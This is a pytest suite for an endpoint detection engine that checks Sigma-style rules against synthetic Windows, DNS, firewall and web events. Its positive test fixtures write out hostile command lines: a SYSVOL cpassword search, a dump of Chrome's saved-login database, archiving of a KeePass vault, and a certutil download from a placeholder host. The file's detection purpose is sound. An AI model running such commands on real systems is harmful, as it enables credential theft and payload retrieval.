from pathlib import Path

import pytest
from test_prod_rule_promotion import APPROVED_RULES

from app.ingestion.normalization import normalize_event
from app.ingestion.source_parsers import _decoded_variants
from app.models.detection import Batch, FimEvent
from app.rules.sigma_loader import (
    SigmaRuleError,
    compile_sigma_rule,
    event_field_value,
    load_sigma_rules,
    normalized_field_name,
)
from app.services import detection_engine


@pytest.fixture(autouse=True)
def clear_correlation_state(correlation_redis):
    detection_engine.correlation_engine.reset()
    yield
    detection_engine.correlation_engine.reset()


def _analyze(monkeypatch, record, hostname="workstation-01"):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *args: False)
    monkeypatch.setattr(detection_engine, "match_event_indicators", lambda _event: [])
    monkeypatch.setattr(detection_engine.rule_repository, "get_states", lambda *_args: {})
    record.setdefault("synthetic", True)
    event = normalize_event(record)
    batch = Batch(agent_id="endpoint-01", hostname=hostname, events=[event])
    return detection_engine.analyze(batch, batch.events[0]), saved


def _process_event(image, command_line, *, parent_image=r"C:\Windows\explorer.exe"):
    return {
        "EventID": 4688,
        "Channel": "Security",
        "timestamp": 1_800_000_000,
        "EventData": {
            "NewProcessName": image,
            "CommandLine": command_line,
            "ParentProcessName": parent_image,
            "SubjectUserName": "LAB\\analyst",
        },
        "Message": "A new process has been created.",
    }


def test_curated_sigma_rules_load_and_replace_migrated_rule_ids():
    rules = load_sigma_rules()
    rules_by_id = {rule["id"]: rule for rule in rules}

    assert {
        4101, 4201, 4202, 4301, 4302, 4303, 4304, 4305, 4306,
        5157, 5158, 5159, 5160, 5161, 5162, 5163, 5164, 5165, 5166,
        5167, 5168, 5169, 5170, 5171, 5172, 5173,
    } <= set(
        rules_by_id
    )
    assert len(rules) == len(rules_by_id)
    assert rules_by_id[4101]["metadata"]["mitre"]["id"] == "T1059"
    assert rules_by_id[4201]["metadata"]["mitre"]["id"] == "T1136.001"
    assert rules_by_id[4301]["metadata"]["required_fields"] == [
        "EventID",
        "Image",
        "CommandLine",
        "User",
    ]


def _phase5_rule_matches(rule_id, record):
    rule = next(rule for rule in load_sigma_rules() if rule["id"] == rule_id)
    event = Batch(
        agent_id="phase5-fixture",
        hostname="phase5-lab",
        events=[normalize_event(record)],
    ).events[0]
    return rule["matcher"](event)


def test_wmi_execution_detects_non_shell_child_spawned_by_wmiprvse():
    calc_path = r"C:\Windows\Temp\det_test_calc.exe"
    assert _phase5_rule_matches(5723, {
        "EventID": "4688",
        "Channel": "Security",
        "EventData": {
            "CreatorProcessName": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
            "NewProcessName": calc_path,
            "CommandLine": calc_path,
        },
    })
    assert not _phase5_rule_matches(
        5723,
        _process_event(calc_path, calc_path),
    )


def test_t1552_006_gpp_credential_search_matches_and_benign_search_does_not():
    assert _phase5_rule_matches(
        5157,
        _process_event(
            r"C:\Windows\System32\findstr.exe",
            r'findstr.exe /s /i cpassword \\domain\SYSVOL\domain\Policies\Groups.xml',
        ),
    )
    assert not _phase5_rule_matches(
        5157,
        _process_event(
            r"C:\Windows\System32\findstr.exe",
            r"findstr.exe /s /i printer \\domain\SYSVOL\domain\Policies",
        ),
    )


def test_t1555_003_browser_credential_database_access_matches_and_benign_sqlite_does_not():
    assert _phase5_rule_matches(
        5158,
        _process_event(
            r"C:\Tools\sqlite3.exe",
            r'sqlite3.exe "C:\Users\analyst\AppData\Local\Google\Chrome\User Data\Default\Login Data" ".dump"',
        ),
    )
    assert not _phase5_rule_matches(
        5158,
        _process_event(
            r"C:\Tools\sqlite3.exe",
            r'sqlite3.exe "C:\Lab\inventory.db" "select count(*)"',
        ),
    )


def test_t1555_005_password_vault_archiving_matches_and_benign_archive_does_not():
    assert _phase5_rule_matches(
        5159,
        _process_event(
            r"C:\Program Files\7-Zip\7z.exe",
            r'7z.exe a C:\Temp\vault.7z "C:\Users\analyst\Documents\Finance.kdbx"',
        ),
    )
    assert not _phase5_rule_matches(
        5159,
        _process_event(
            r"C:\Program Files\7-Zip\7z.exe",
            r"7z.exe a C:\Temp\logs.7z C:\Lab\logs\*.txt",
        ),
    )


def test_t1556_001_authentication_package_registry_change_matches_and_unrelated_change_does_not():
    assert _phase5_rule_matches(
        5160,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKLM\System\CurrentControlSet\Control\Lsa\Authentication Packages",
                "Details": "custom-auth-package.dll",
            },
            "Message": "Synthetic registry value set.",
        },
    )
    assert not _phase5_rule_matches(
        5160,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKLM\Software\Vendor\Product\InstallPath",
                "Details": r"C:\Program Files\Vendor",
            },
            "Message": "Synthetic benign registry value set.",
        },
    )


def test_t1556_008_network_provider_registry_change_matches_and_unrelated_change_does_not():
    assert _phase5_rule_matches(
        5161,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKLM\System\CurrentControlSet\Control\NetworkProvider\Order",
                "Details": "LanmanWorkstation,CustomProvider",
            },
            "Message": "Synthetic network provider order change.",
        },
    )
    assert not _phase5_rule_matches(
        5161,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKLM\Software\Vendor\Product\InstallPath",
                "Details": r"C:\Program Files\Vendor",
            },
            "Message": "Synthetic benign registry value set.",
        },
    )


def test_t1037_001_logon_script_registry_change_matches_and_unrelated_change_does_not():
    assert _phase5_rule_matches(
        5162,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKCU\Environment\UserInitMprLogonScript",
                "Details": r"C:\Users\analyst\Scripts\logon.cmd",
            },
            "Message": "Synthetic per-user logon script registry change.",
        },
    )
    assert not _phase5_rule_matches(
        5162,
        {
            "EventID": 13,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetObject": r"HKCU\Environment\TEMP",
                "Details": r"C:\Temp",
            },
            "Message": "Synthetic benign environment registry change.",
        },
    )


def test_t1037_003_sysvol_logon_script_creation_matches_and_non_script_file_does_not():
    assert _phase5_rule_matches(
        5163,
        {
            "EventID": 11,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetFilename": r"C:\Windows\SYSVOL\domain\scripts\logon.cmd",
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            },
            "Message": "Synthetic script creation in SYSVOL.",
        },
    )
    assert not _phase5_rule_matches(
        5163,
        {
            "EventID": 11,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "TargetFilename": r"C:\Windows\SYSVOL\domain\scripts\readme.txt",
                "Image": r"C:\Windows\System32\notepad.exe",
            },
            "Message": "Synthetic non-script file creation in SYSVOL.",
        },
    )


def test_t1053_002_at_job_creation_matches_and_benign_execution_does_not():
    assert _phase5_rule_matches(
        5164,
        _process_event(
            r"C:\Windows\System32\at.exe",
            "at.exe 23:00 /every:M cmd.exe /c approved-maintenance.cmd",
        ),
    )
    assert not _phase5_rule_matches(
        5164,
        _process_event(
            r"C:\Windows\System32\at.exe",
            "at.exe",
        ),
    )


def test_encoded_powershell_alerts_and_approved_admin_powershell_lookalike_does_not(
    monkeypatch,
):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -EncodedCommand QUJDRA==",
        ),
    )
    assert count == 1
    assert saved[0][3:6] == (4301, 10, "Encoded or hidden PowerShell process")
    assert "CommandLine=powershell.exe -EncodedCommand QUJDRA==" in saved[0][7]
    assert "MITRE=T1059.001" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "powershell.exe -NoProfile -File C:\\Admin\\maintenance.ps1",
        ),
    )
    assert count == 0
    assert saved == []


def test_sam_access_rule_ignores_docker_and_benign_registry_queries():
    rule = next(rule for rule in load_sigma_rules() if rule["id"] == 5009)
    docker_event = Batch(
        agent_id="endpoint-01",
        hostname="workstation-01",
        events=[
            normalize_event(
                _process_event(
                    r"C:\Program Files\Docker\Docker\resources\bin\docker.exe",
                    "docker.exe compose exec --label access=SAM api",
                )
            )
        ],
    ).events[0]
    benign_registry_event = Batch(
        agent_id="endpoint-01",
        hostname="workstation-01",
        events=[
            normalize_event(
                _process_event(
                    r"C:\Windows\System32\reg.exe",
                    r"reg.exe query HKLM\Software",
                )
            )
        ],
    ).events[0]

    assert rule["matcher"](docker_event) is False
    assert rule["matcher"](benign_registry_event) is False


def test_lolbin_matching_requires_expected_image_and_arguments(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -urlcache -split -f https://example.invalid/file",
        ),
    )
    assert count == 2
    assert saved[0][3] == 4302
    assert saved[1][3] == 9202
    assert "Image=C:\\Windows\\System32\\certutil.exe" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\certutil.exe",
            "certutil.exe -hashfile C:\\Program Files\\app\\installer.exe SHA256",
        ),
    )
    assert count == 0
    assert saved == []


def test_office_updater_and_unusual_word_in_non_office_command_are_benign(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Program Files\Microsoft Office\root\Office16\OfficeClickToRun.exe",
            "OfficeClickToRun.exe /update",
            parent_image=(
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
            ),
        ),
    )
    assert count == 0
    assert saved == []

    count, saved = _analyze(
        monkeypatch,
        _process_event(
            r"C:\Windows\System32\notepad.exe",
            "notepad.exe C:\\Lab\\powershell-notes.txt",
        ),
    )
    assert count == 0
    assert saved == []


def test_lsass_process_access_requires_target_and_selected_access_mask(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 10,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "timestamp": 1_800_000_000,
            "EventData": {
                "SourceImage": r"C:\Program Files\Lab\inspector.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1010",
                "CallTrace": "sampled trace",
                "User": "LAB\\analyst",
            },
            "Message": "Process accessed.",
        },
    )
    assert count == 1
    assert saved[0][3] == 4303
    assert "TargetImage=C:\\Windows\\System32\\lsass.exe" in saved[0][7]
    assert "GrantedAccess=0x1010" in saved[0][7]

    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 10,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventData": {
                "SourceImage": r"C:\Program Files\Security\scanner.exe",
                "TargetImage": r"C:\Windows\System32\notepad.exe",
                "GrantedAccess": "0x1010",
            },
            "Message": "Process accessed.",
        },
    )
    assert count == 0
    assert saved == []


@pytest.mark.parametrize(
    ("event_id", "channel", "event_data", "rule_id"),
    [
        ("7045", "System", {"ServiceName": "LabAgent"}, 4304),
        ("4698", "Security", {"TaskName": "\\Lab\\Maintenance"}, 4305),
        ("1102", "Security", {"SubjectUserName": "LAB\\admin"}, 4306),
    ],
)
def test_persistence_and_log_clear_events_alert_with_structured_evidence(
    monkeypatch, event_id, channel, event_data, rule_id
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": channel,
            "timestamp": 1_800_000_000,
            "EventData": event_data,
            "Message": "Sanitized Windows event.",
        },
    )
    assert count == 1
    assert saved[0][3] == rule_id
    assert f"EventID={event_id}" in saved[0][7]
    assert f"Channel={channel}" in saved[0][7]


@pytest.mark.parametrize(
    ("event_id", "channel", "event_data"),
    [
        (4738, "Security", {"TargetUserName": "lab-user"}),
        (7046, "System", {"ServiceName": "LabAgent"}),
        (4702, "Security", {"TaskName": "\\Lab\\Maintenance"}),
        (1101, "Security", {"SubjectUserName": "LAB\\admin"}),
    ],
)
def test_account_persistence_and_audit_rules_reject_other_event_ids(
    monkeypatch, event_id, channel, event_data
):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": channel,
            "EventData": event_data,
            "Message": "Sanitized nearby Windows event.",
        },
    )

    assert count == 0
    assert saved == []


def test_benign_installer_service_event_is_reported_as_reviewable_change(monkeypatch):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": 7045,
            "Channel": "System",
            "EventData": {
                "ServiceName": "ApprovedUpdater",
                "ImagePath": r"C:\Program Files\Vendor\updater-service.exe",
                "AccountName": "LocalSystem",
            },
            "Message": "A service was installed by approved software.",
        },
    )

    # Rule 4304 flags a service installation, not maliciousness; benign installs
    # remain reviewable alerts until allowlisting/tuning is implemented.
    assert count == 1
    assert saved[0][3] == 4304


def test_sigma_count_correlation_uses_field_host_and_time_window(monkeypatch):
    definition = {
        "title": "Repeated failed logons",
        "rule_id": 9901,
        "description": "Test correlation rule.",
        "level": "medium",
        "logsource": {
            "product": "windows",
            "service": "security",
            "category": "authentication",
        },
        "detection": {
            "selection": {"EventID": "4625"},
            "condition": "selection",
        },
        "correlation": {"field": "IpAddress", "count": 2, "timeframe": "60s"},
        "mitre": {"id": "T1110.001", "name": "Password Guessing"},
        "required_fields": ["EventID", "IpAddress", "TargetUserName", "LogonType"],
        "severity_rationale": "Review repeated failures.",
        "benign_explanations": ["Mistyped passwords."],
        "tuning": ["Set threshold from baseline."],
    }
    test_rule = compile_sigma_rule(definition, Path("correlation-test.yml"))
    monkeypatch.setattr(detection_engine, "RULES", [test_rule])
    monkeypatch.setattr(
        detection_engine.rule_repository,
        "enabled_rule_ids",
        lambda: frozenset({*detection_engine._RULES_BY_ID, test_rule["id"]}),
    )

    first, first_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_000,
            "EventData": {
                "IpAddress": "192.0.2.55",
                "TargetUserName": "lab-user",
                "LogonType": "3",
            },
            "Message": "Logon failure.",
        },
    )
    count, alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_010,
            "synthetic": False,
            "EventData": {"IpAddress": "192.0.2.55"},
            "Message": "Operational event must not join synthetic state.",
        },
    )
    assert count == 0
    assert alerts == []

    count, alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_020,
            "EventData": {"IpAddress": "192.0.2.55"},
            "Message": "Different host must not join correlation state.",
        },
        hostname="workstation-02",
    )
    assert count == 0
    assert alerts == []

    second, second_alerts = _analyze(
        monkeypatch,
        {
            "EventID": 4625,
            "Channel": "Security",
            "timestamp": 1_800_000_030,
            "EventData": {
                "IpAddress": "192.0.2.55",
                "TargetUserName": "lab-user",
                "LogonType": "3",
            },
            "Message": "Logon failure.",
        },
    )

    assert first == 0
    assert first_alerts == []
    assert second == 1
    assert second_alerts[0][3] == 9901
    assert "CorrelationField=IpAddress" in second_alerts[0][7]
    assert "CorrelationValue=192.0.2.55" in second_alerts[0][7]
    assert "Count=2" in second_alerts[0][7]


def test_recon_404_sigma_rule_correlates_synthetic_web_events(monkeypatch):
    for index in range(8):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "web_server",
                "platform": "generic",
                "source_ip": "198.51.100.24",
                "url": f"/missing-{index}",
                "status_code": 404,
                "timestamp": 1_800_000_000 + index,
                "Message": f"GET /missing-{index}",
            },
            hostname="public-web-01",
        )
        assert count == 0
        assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "source_type": "web_server",
            "platform": "generic",
            "source_ip": "198.51.100.24",
            "url": "/missing-8",
            "status_code": 404,
            "timestamp": 1_800_000_008,
            "Message": "GET /missing-8",
        },
        hostname="public-web-01",
    )
    assert count == 1
    assert saved[0][3] == 5202
    assert "CorrelationValue=198.51.100.24" in saved[0][7]
    assert "Count=9" in saved[0][7]


def test_rule_5203_dns_high_volume_positive(monkeypatch):
    alerts = []
    for index in range(13):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "dns",
                "platform": "generic",
                "timestamp": 1_800_100_000 + index,
                "EventData": {
                    "SourceIp": "198.51.100.24",
                    "DNSQuery": f"host-{index}.example.org",
                },
                "Message": f"DNS query host-{index}.example.org",
            },
            hostname="dns-test-01",
        )
        alerts.extend(saved)
        if index < 11:
            assert count == 0
            assert saved == []
        elif index == 11:
            assert count == 1
            assert saved[0][3] == 5203
            assert "CorrelationValue=198.51.100.24" in saved[0][7]
            assert "Count=12" in saved[0][7]
        else:
            assert count == 0
            assert saved == []
    assert len(alerts) == 1


def test_rule_5203_dns_high_volume_negative(monkeypatch):
    alerts = []
    for index in range(11):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "dns",
                "platform": "generic",
                "timestamp": 1_800_200_000 + index,
                "EventData": {
                    "SourceIp": "198.51.100.24",
                    "DNSQuery": f"host-{index}.example.org",
                },
                "Message": f"DNS query host-{index}.example.org",
            },
            hostname="dns-test-01",
        )
        alerts.extend(saved)
        assert count == 0
        assert saved == []
    assert alerts == []


def test_rule_5203_dns_high_volume_ignores_repeated_identical_queries(monkeypatch):
    for index in range(30):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "dns",
                "platform": "generic",
                "timestamp": 1_800_200_100 + index,
                "EventData": {
                    "SourceIp": "198.51.100.24",
                    "DNSQuery": "update.example.org",
                },
                "Message": "DNS query update.example.org",
            },
            hostname="dns-test-01",
        )
        assert count == 0
        assert saved == []


def test_rule_5203_dns_high_volume_counts_distinct_names_despite_retries(monkeypatch):
    alerts = []
    timestamp = 1_800_200_200
    for _ in range(3):
        for index in range(11):
            count, saved = _analyze(
                monkeypatch,
                {
                    "source_type": "dns",
                    "platform": "generic",
                    "timestamp": timestamp,
                    "EventData": {
                        "SourceIp": "198.51.100.24",
                        "DNSQuery": f"host-{index}.example.org",
                    },
                    "Message": f"DNS query host-{index}.example.org",
                },
                hostname="dns-test-01",
            )
            timestamp += 1
            alerts.extend(saved)
            assert count == 0
            assert saved == []

    count, saved = _analyze(
        monkeypatch,
        {
            "source_type": "dns",
            "platform": "generic",
            "timestamp": timestamp,
            "EventData": {
                "SourceIp": "198.51.100.24",
                "DNSQuery": "host-11.example.org",
            },
            "Message": "DNS query host-11.example.org",
        },
        hostname="dns-test-01",
    )
    alerts.extend(saved)

    assert count == 1
    assert len(alerts) == 1
    assert saved[0][3] == 5203
    assert "DistinctCount=12" in saved[0][7]


@pytest.mark.parametrize(
    ("rule_id", "url", "threshold"),
    [
        (5206, "/server-info", 4),
        (5207, "/employees", 5),
        (5208, "/locations", 5),
    ],
)
def test_recon_partial_information_rules_correlate_web_events(
    monkeypatch, rule_id, url, threshold
):
    for index in range(threshold):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "web_server",
                "platform": "generic",
                "source_ip": "198.51.100.50",
                "url": url,
                "status_code": 200,
                "timestamp": 1_800_000_100 + index,
                "Message": f"GET {url}",
            },
            hostname="public-web-02",
        )

    assert count == 1
    assert saved[0][3] == rule_id
    assert f"Count={threshold}" in saved[0][7]


def test_recon_ip_block_rule_counts_distinct_destinations(monkeypatch):
    destinations = [f"203.0.113.{index}" for index in range(1, 9)]
    destinations += [destinations[0], "203.0.113.9"]
    for index, destination in enumerate(destinations):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "198.51.100.24",
                "destination_ip": destination,
                "destination_port": 443,
                "direction": "RECEIVE",
                "timestamp": 1_800_000_200 + index,
                "Message": f"Firewall connection to {destination}:443",
            },
            hostname="edge-firewall-01",
        )

    assert count == 1
    assert saved[0][3] == 5209
    assert "DistinctField=DestinationIp" in saved[0][7]
    assert "DistinctCount=9" in saved[0][7]


def test_recon_ip_block_rule_ignores_outbound_connections(monkeypatch):
    for index in range(9):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": f"203.0.113.{index + 1}",
                "destination_port": 443,
                "direction": "SEND",
                "timestamp": 1_800_000_250 + index,
                "Message": "Outbound firewall connection.",
            },
            hostname="windows-host-01",
        )

    assert count == 0
    assert saved == []


def test_recon_port_sweep_rule_counts_distinct_destination_ports(monkeypatch):
    ports = [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 465, 587, 993, 995, 3389]
    for index, port in enumerate(ports):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": "192.0.2.10",
                "destination_port": port,
                "protocol": "TCP",
                "direction": "RECEIVE",
                "timestamp": 1_800_000_300 + index,
                "Message": f"Firewall connection to 192.0.2.10:{port}",
            },
            hostname="windows-host-01",
        )

    assert count == 1
    assert saved[0][3] == 5210
    assert "DistinctField=DestinationPort" in saved[0][7]
    assert "DistinctCount=15" in saved[0][7]


def test_recon_port_sweep_rule_ignores_fewer_than_four_distinct_ports(monkeypatch):
    for index, port in enumerate([22, 23, 80]):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": "192.0.2.10",
                "destination_port": port,
                "direction": "RECEIVE",
                "timestamp": 1_800_000_320 + index,
                "Message": f"Firewall connection to 192.0.2.10:{port}",
            },
            hostname="windows-host-01",
        )

    assert count == 0
    assert saved == []


def test_recon_port_sweep_rule_ignores_loopback_source(monkeypatch):
    for index, port in enumerate([22, 23, 25, 53, 80]):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "127.0.0.1",
                "destination_ip": "127.0.0.1",
                "destination_port": port,
                "direction": "RECEIVE",
                "timestamp": 1_800_000_350 + index,
                "Message": "Loopback firewall connection.",
            },
            hostname="windows-host-01",
        )

    assert count == 0
    assert saved == []


def test_recon_port_sweep_rule_ignores_outbound_connections(monkeypatch):
    for index, port in enumerate([22, 23, 25, 53, 80]):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": "192.0.2.10",
                "destination_port": port,
                "direction": "SEND",
                "timestamp": 1_800_000_400 + index,
                "Message": f"Firewall outbound connection to 192.0.2.10:{port}",
            },
            hostname="windows-host-01",
        )

    assert count == 0
    assert saved == []


def test_recon_firewall_scan_rules_ignore_allowed_connections(monkeypatch):
    for index in range(12):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": f"192.0.2.{index + 1}",
                "destination_port": 1000 + index,
                "direction": "RECEIVE",
                "action": "ALLOW",
                "timestamp": 1_800_000_500 + index,
                "Message": "Allowed inbound firewall connection.",
            },
            hostname="windows-host-01",
        )
        assert count == 0
        assert saved == []


def test_recon_firewall_scan_rules_ignore_broadcast_destinations(monkeypatch):
    for index in range(12):
        count, saved = _analyze(
            monkeypatch,
            {
                "source_type": "firewall",
                "platform": "generic",
                "source_ip": "192.0.2.91",
                "destination_ip": f"224.0.0.{index + 1}",
                "destination_port": 1000 + index,
                "direction": "RECEIVE",
                "action": "DROP",
                "timestamp": 1_800_000_600 + index,
                "Message": "Blocked broadcast firewall connection.",
            },
            hostname="windows-host-01",
        )
        assert count == 0
        assert saved == []


@pytest.mark.parametrize(
    ("destination_ip", "expected_alerts"),
    [("192.0.2.10", 1), ("224.0.0.251", 0)],
)
def test_wfp_port_scan_only_alerts_for_remote_unicast_destinations(
    monkeypatch, destination_ip, expected_alerts
):
    alerts = []
    for index, port in enumerate([21, 22, 23, 25, 53, 80, 443, 445, 3389, 8080]):
        count, saved = _analyze(
            monkeypatch,
            {
                "EventID": 5157,
                "Channel": "Security",
                "platform": "windows",
                "timestamp": 1_800_000_700 + index,
                "EventData": {
                    "SourceIp": "192.0.2.91",
                    "DestinationIp": destination_ip,
                    "DestinationPort": port,
                    "Protocol": "6",
                },
                "Message": "Windows Filtering Platform blocked a connection.",
            },
            hostname="windows-host-01",
        )
        alerts.extend(saved)

    assert len(alerts) == expected_alerts
    if alerts:
        assert alerts[0][3] == 5211
        assert "DistinctCount=10" in alerts[0][7]


@pytest.mark.parametrize("event_id", ["1116", "1117"])
def test_windows_defender_malware_detection_alerts(monkeypatch, event_id):
    count, saved = _analyze(
        monkeypatch,
        {
            "EventID": event_id,
            "Channel": "Microsoft-Windows-Windows Defender/Operational",
            "platform": "windows",
            "timestamp": 1_800_000_800,
            "hostname": "Win-Bry-Vm-01",
            "Message": "Virus:DOS/EICAR_Test_File",
        },
        hostname="Win-Bry-Vm-01",
    )

    assert count == 1
    assert saved[0][3] == 6024


def test_sigma_subset_rejects_unsupported_condition_syntax():
    definition = {
        "title": "Unsupported condition",
        "rule_id": 9902,
        "description": "Test invalid construct.",
        "level": "low",
        "logsource": {
            "product": "windows",
            "service": "security",
            "category": "authentication",
        },
        "detection": {
            "selection": {"EventID": "4625"},
            "condition": "1 of selection*",
        },
        "mitre": {"id": "T1110.001", "name": "Password Guessing"},
        "required_fields": ["EventID"],
        "severity_rationale": "Test.",
        "benign_explanations": ["Test."],
        "tuning": ["Test."],
    }

    with pytest.raises(SigmaRuleError, match="unsupported condition syntax"):
        compile_sigma_rule(definition, Path("unsupported.yml"))


def test_missing_sigma_directory_fails_explicitly(tmp_path):
    with pytest.raises(SigmaRuleError, match="directory does not exist"):
        load_sigma_rules(tmp_path / "missing")


def test_field_mapping_pipeline_drives_runtime_normalization():
    event = FimEvent.model_validate(
        normalize_event({
            "source": "fim",
            "file_path": "C:\\Windows\\System32\\drivers\\etc\\hosts",
            "change_type": "modified",
            "log": "modified hosts",
        })
    )

    assert normalized_field_name("TargetFilename") == "file_path"
    assert normalized_field_name("unmapped_sigma_field") is None
    assert event_field_value(event, "TargetFilename") == (
        "C:\\Windows\\System32\\drivers\\etc\\hosts"
    )


def test_native_producer_metadata_and_fixtures_do_not_impersonate_firewall():
    from ruamel.yaml import YAML

    root = Path(__file__).resolve().parents[1]
    yaml = YAML(typ="safe")
    rules = {}
    for path in (root / "app/rules/sigma").rglob("*.yml"):
        rule = yaml.load(path)
        rules[rule["rule_id"]] = rule
    fixtures = yaml.load(root / "tests/fixtures/phase3_events.yml")["events"]

    ndr_ids = {
        5857, 5858, 5859, 5862, 5863, 5864, 5865, 5866,
        5869, 5877, 5889, 5909, 5910, 5911, 5912, 5913,
    }
    for rule_id in ndr_ids:
        assert rules[rule_id]["logsource"]["service"] == [
            "suricata", "suricata_alert", "suricata_flow", "zeek"
        ]
    for rule_id in (5860, 5861):
        assert rules[rule_id]["logsource"]["service"] == [
            "dns", "suricata", "suricata_alert", "zeek"
        ]
    for rule_id in {5902, 5903, 5904, 5905, 5906, 5907, 5908, 5914}:
        assert rules[rule_id]["logsource"]["service"] == "m365_audit"
        assert rules[rule_id]["logsource"]["category"] == "audit"
    for rule_id in range(5915, 5921):
        assert rules[rule_id]["logsource"]["service"] == "aws_cloudtrail"
        assert rules[rule_id]["logsource"]["category"] == "audit"
    for rule_id in range(5922, 5927):
        assert rules[rule_id]["logsource"]["service"] == "yara"
        assert rules[rule_id]["logsource"]["category"] == "audit"
    assert rules[5212]["logsource"]["service"] == "suricata_alert"
    assert rules[5930]["logsource"]["service"] == "windows_etw"
    for rule_id in (5931, 5932):
        assert rules[rule_id]["logsource"]["service"] == ["windows_etw", "defender"]
        assert rules[rule_id]["logsource"]["product"] == "windows"
    for rule_id in (5209, 5210):
        assert rules[rule_id]["logsource"]["service"] == "firewall"
        assert rules[rule_id]["logsource"]["category"] == "network_connection"

    expected_sources = {
        **{rule_id: {"suricata_alert", "zeek"} for rule_id in ndr_ids},
        **{rule_id: {"m365_audit"} for rule_id in range(5902, 5909)},
        5914: {"m365_audit"},
        **{rule_id: {"aws_cloudtrail"} for rule_id in range(5915, 5921)},
        **{rule_id: {"yara"} for rule_id in range(5922, 5927)},
        5212: {"suricata_alert"},
    }
    for rule_id, allowed in expected_sources.items():
        for polarity in ("positive", "negative"):
            fixture_name = rules[rule_id]["test_events"][polarity]
            event = Batch(
                agent_id="metadata-fixture",
                hostname="metadata-lab",
                events=[normalize_event(fixtures[fixture_name])],
            ).events[0]
            assert event.source_type in allowed, (rule_id, polarity, event.source_type)

    for rule_id, channel in {
        5930: "windows-silketw",
        5931: "Microsoft-Windows-Windows Defender/Operational",
        5932: "Microsoft-Windows-Windows Defender/Operational",
    }.items():
        for polarity in ("positive", "negative"):
            fixture_name = rules[rule_id]["test_events"][polarity]
            event = Batch(
                agent_id="metadata-fixture",
                hostname="metadata-lab",
                events=[normalize_event(fixtures[fixture_name])],
            ).events[0]
            assert event.platform == "windows"
            assert event.channel == channel
            assert event.source_type != "firewall"


def test_rule_availability_covers_approved_windows_and_linux_profiles():
    from tools.validate_rules import read_profiles, validate

    profiles = read_profiles()
    assert "4625" in profiles["default"]["security"]
    assert "4104" in profiles["default"][
        "microsoft-windows-powershell/operational"
    ]
    assert "7045" in profiles["default"]["system"]
    assert "*" in profiles["default"]["firewall"]
    assert "*" in profiles["linux"]["linux-auth"]
    assert "*" in profiles["linux"]["linux-auditd"]
    assert {"suricata", "suricata_alert", "suricata_flow", "zeek"} <= set(profiles["ndr"])
    assert {"aws_cloudtrail", "m365_audit"} <= set(profiles["cloud"])
    assert "yara" in profiles["yara"]
    assert "windows-silketw" in profiles["windows_etw"]
    assert "threat-intel" in profiles["threat_intel"]

    report = validate()
    assert report["errors"] == []
    summary = report["summary"]
    assert summary["total"] == len(report["rules"])
    assert summary["errors"] == 0
